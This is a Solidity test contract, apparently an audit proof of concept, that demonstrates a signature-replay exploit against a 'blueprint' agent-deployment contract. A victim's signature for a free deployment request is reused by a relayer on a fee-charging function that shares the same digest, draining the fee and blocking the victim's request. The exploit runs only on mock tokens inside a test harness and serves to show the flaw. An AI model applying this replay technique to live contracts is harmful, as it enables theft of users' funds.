// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L04_r2 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 1 ether;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address relayer = address(0xBEEF);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();

        mockToken.mint(victim, 10 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // Victim signs a deployment request digest (intended for the free
        // createProjectIDAndDeploymentRequestWithSig path).
        bytes memory sig = _sign(pid, proposal, url);

        // Relayer reuses the same signature against createAgentWithTokenWithSig,
        // which shares the identical digest and charges the victim the agent fee.
        vm.prank(relayer);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );
        assertTrue(reqId != bytes32(0), "relayer replay did not create request");

        // Victim's intended free deployment request is now blocked.
        vm.prank(victim);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        // Harmful outcome: victim was charged the create-agent fee despite only
        // ever signing a deployment request.
        assertEq(mockToken.balanceOf(victim), 10 ether - COST, "victim was not charged via signature replay");
    }
}

